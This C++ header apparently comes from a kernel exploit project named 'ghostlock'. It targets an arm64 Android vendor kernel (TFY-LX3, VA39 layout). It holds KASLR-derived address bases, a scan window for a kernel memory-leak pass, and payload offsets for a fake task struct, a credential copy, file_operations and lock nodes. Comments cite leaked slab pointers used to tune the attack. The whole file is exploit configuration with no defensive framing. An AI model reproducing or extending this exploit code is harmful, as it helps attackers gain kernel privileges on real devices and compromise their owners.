#ifndef GHOSTLOCK_TARGET_CONSTANTS_HPP
#define GHOSTLOCK_TARGET_CONSTANTS_HPP

#include <cstddef>
#include <cstdint>
#include <limits>
#include <optional>
#include <type_traits>

namespace ghostlock::target {
    namespace address {
        inline constexpr std::uintptr_t kImageTextBase = 0xffffffc080000000ULL;
        inline constexpr std::uintptr_t kMtkVirtualBase = 0xffffffc000000000ULL;
        inline constexpr std::uintptr_t kPageOffset = 0xffffff8000000000ULL;
        inline constexpr std::uintptr_t kPhysicalOffset = 0x80000000ULL;
        /* PAGE_OFFSET of the pre-5.4 (non-flipped) arm64 VA layout used by 4.x
         * vendor kernels (VA_BITS=39, 4K): the 256GB linear map runs from here
         * to the top of the kernel VA range, and modules/vmalloc/vmemmap live
         * below it. 5.4+ flipped layouts (commit 14c127c957c1) run the linear
         * map from kPageOffset instead; address_space picks the base from the
         * kernel generation in uname_r. Evidence (2026-12-23): boot#7 slab
         * pointers 0xffffffebe98630c0/0xffffffebc13b83c0 are only inside the
         * linear region with this base (X <= 247GB bound holds); with
         * kPageOffset they would need X ~= 424..431GB, past the seed bound. */
        inline constexpr std::uintptr_t kLinearMapBase = 0xffffffc000000000ULL;
        /* TFY-LX3 port: VA39 layout. The linear map spans
         * [PAGE_OFFSET(VA_BITS=39) = 0xffffffc000000000, +256GB). KASLR
         * lowers memstart_addr by a per-boot, 1GB-aligned random amount, so
         * the map actually lives at PAGE_OFFSET + X and its end is the top of
         * the VA39 range. The scan window therefore reaches the top, minus
         * the last 1GB: __run_mm_leak_pass rounds the last thread's end up
         * to COARSE_SZ (1GB), and an unaligned end would wrap to 0 and leave
         * that thread empty. The window start stays at the bottom of the VA39
         * range so the image-alias addresses pass-2 writes remain in range. */
        inline constexpr std::uintptr_t kKernelSnitchIdentityStart =
                0xffffff8000000000ULL;
        inline constexpr std::uintptr_t kKernelSnitchIdentityEnd =
                0xffffffffc0000000ULL;
        inline constexpr std::uintptr_t kDirectMapBase = 0xffffff8000000000ULL;
        /* TFY-LX3 VA39: raised so in_direct_map() also accepts the linear-map
         * targets (child_task/spray pages at PAGE_OFFSET + X). The base stays
         * put so the image-alias targets (0xffffff9x...) remain in range. */
        inline constexpr std::uintptr_t kDirectMapEnd =
                0xffffffffc0000000ULL;
        /* 4.19 arm64 (pre-flip, VA39): VMEMMAP_START = PAGE_OFFSET -
         * VMEMMAP_SIZE with VMEMMAP_SIZE = 1 << (VA_BITS - PAGE_SHIFT - 1 +
         * STRUCT_PAGE_MAX_SHIFT) = 1 << (39-12-1+6) = 4GB (vendor
         * memory.h:50,68). Inert today: no consumer outside target.h; the
         * 0xfffffffe00000000 value was a flipped-layout leftover flagged by
         * the v17 second opinion. */
        inline constexpr std::uintptr_t kVmemmapStart = 0xffffffbf00000000ULL;
    } // namespace address

    namespace payload {
        inline constexpr std::size_t kLockOffset = 0x0e80;
        inline constexpr std::size_t kWaiterOffset = 0x1180;
        inline constexpr std::size_t kFileOperationsOffset = 0x0f80;
        inline constexpr std::size_t kRightNodeOffset = 0x1240;
        inline constexpr std::size_t kLeftNodeOffset = 0x1260;
        inline constexpr std::size_t kFakeTaskOffset = 0x1280;
        inline constexpr std::size_t kCredentialCopyOffset = 0x1080;
        inline constexpr std::size_t kTcpFakeTaskOffset = 0x5800;
        inline constexpr std::size_t kTcpCredentialCopyOffset = 0x6800;
    } // namespace payload

    template<typename Domain>
    class KernelAddress final {
    public:
        constexpr KernelAddress() noexcept = default;

        explicit constexpr KernelAddress(std::uintptr_t value) noexcept
            : value_(value) {
        }

        [[nodiscard]] constexpr std::uintptr_t value() const noexcept {
            return value_;
        }

        [[nodiscard]] constexpr std::optional<KernelAddress> checked_add(
            std::uintptr_t offset) const noexcept {
            if (offset > std::numeric_limits<std::uintptr_t>::max() - value_) {
                return std::nullopt;
            }
            return KernelAddress(value_ + offset);
        }

        friend constexpr bool operator==(KernelAddress, KernelAddress) = default;

    private:
        std::uintptr_t value_ = 0;
    };

    struct ImageAddressDomain final {
    };

    struct DirectMapAddressDomain final {
    };

    struct PhysicalAddressDomain final {
    };

    static_assert(std::is_standard_layout_v<KernelAddress<ImageAddressDomain> >);
    static_assert(std::is_trivially_copyable_v<KernelAddress<ImageAddressDomain> >);
    static_assert(sizeof(KernelAddress<ImageAddressDomain>) == sizeof(std::uintptr_t));
    static_assert(alignof(KernelAddress<ImageAddressDomain>) == alignof(std::uintptr_t));

    static_assert(address::kImageTextBase == 0xffffffc080000000ULL);
    static_assert(address::kMtkVirtualBase == 0xffffffc000000000ULL);
    static_assert(address::kPageOffset == address::kDirectMapBase);
    /* TFY-LX3 VA39: the snitch scan window starts below PAGE_OFFSET
     * (0xffffffc0...) so the image-alias addresses pass-2 writes stay in
     * range; the old equality held only for VA48 devices. The end is 1GB
     * aligned because kernelsnitch rounds thread ranges up to COARSE_SZ. */
    static_assert(address::kKernelSnitchIdentityStart >= address::kDirectMapBase);
    static_assert(address::kKernelSnitchIdentityEnd <= address::kDirectMapEnd);
    static_assert(address::kKernelSnitchIdentityStart % (1ULL << 30) == 0);
    static_assert(address::kKernelSnitchIdentityEnd % (1ULL << 30) == 0);
    static_assert(payload::kLockOffset == 0x0e80);
    static_assert(payload::kFileOperationsOffset == 0x0f80);
    static_assert(payload::kCredentialCopyOffset == 0x1080);
    static_assert(payload::kWaiterOffset == 0x1180);
    static_assert(payload::kRightNodeOffset == 0x1240);
    static_assert(payload::kLeftNodeOffset == 0x1260);
    static_assert(payload::kFakeTaskOffset == 0x1280);
    static_assert(payload::kTcpFakeTaskOffset == 0x5800);
    static_assert(payload::kTcpCredentialCopyOffset == 0x6800);
} // namespace ghostlock::target

#endif
